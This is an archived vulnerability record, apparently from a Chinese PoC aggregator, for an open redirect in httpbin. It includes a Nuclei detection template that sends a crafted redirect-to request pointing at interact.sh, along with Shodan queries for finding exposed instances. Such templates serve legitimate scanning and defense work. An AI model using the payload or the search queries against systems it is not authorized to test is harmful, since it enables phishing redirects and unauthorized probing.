---
title: 'httpbin-open-redirect: HTTPBin - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: ''
product: httpbin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/httpbin/httpbin-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/xt4xCuj8AlUeUbBWsiYbwogFP6rMKZ3Lijej4bv-4nKoLJSWGj6MuOHZLyoCddsLJyX3RFBu3xlCHo1iSvbe
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/httpbin/httpbin-open-redirect.yaml
- https://s4e.io/tools/httpbin-open-redirect
- https://httpbin.org/
- https://httpbin.io/
- https://github.com/postmanlabs/httpbin/issues/585
- https://apievangelist.com/2021/08/12/what-is-httpbin-and-what-can-you-do-with-the-api/
---

# httpbin-open-redirect: HTTPBin - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xt4xCuj8AlUeUbBWsiYbwogFP6rMKZ3Lijej4bv-4nKoLJSWGj6MuOHZLyoCddsLJyX3RFBu3xlCHo1iSvbe) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：httpbin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

HTTPBin contains an open redirect vulnerability. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: httpbin-open-redirect

info:
  name: HTTPBin - Open Redirect
  author: Adam Crosser
  severity: medium
  description: HTTPBin contains an open redirect vulnerability. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://github.com/postmanlabs/httpbin
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
  metadata:
    max-request: 1
    shodan-query:
      - html:"https://github.com/requests/httpbin"
      - title:"httpbin.org"
  tags: redirect,httpbin,oss,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/redirect-to?url=https%3A%2F%2Finteract.sh"

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - 'location == "https://interact.sh"'

      - type: status
        status:
          - 302
# digest: 4b0a004830460221009f12b862e6e615be303736e33591f556e8e5634a6a0d80a669ed1b135bfa9dca022100a5f34442445f51685ecdcdcb4f164318de04c8716b3d62e032622ab8f6c11e65:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_httpbin-open-redirect-httpbin-open-redirect.yaml`](../../pocs/2025/2025_httpbin-open-redirect-httpbin-open-redirect.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/httpbin/httpbin-open-redirect.yaml
- https://s4e.io/tools/httpbin-open-redirect
- https://httpbin.org/
- https://httpbin.io/
- https://github.com/postmanlabs/httpbin/issues/585
- https://apievangelist.com/2021/08/12/what-is-httpbin-and-what-can-you-do-with-the-api/
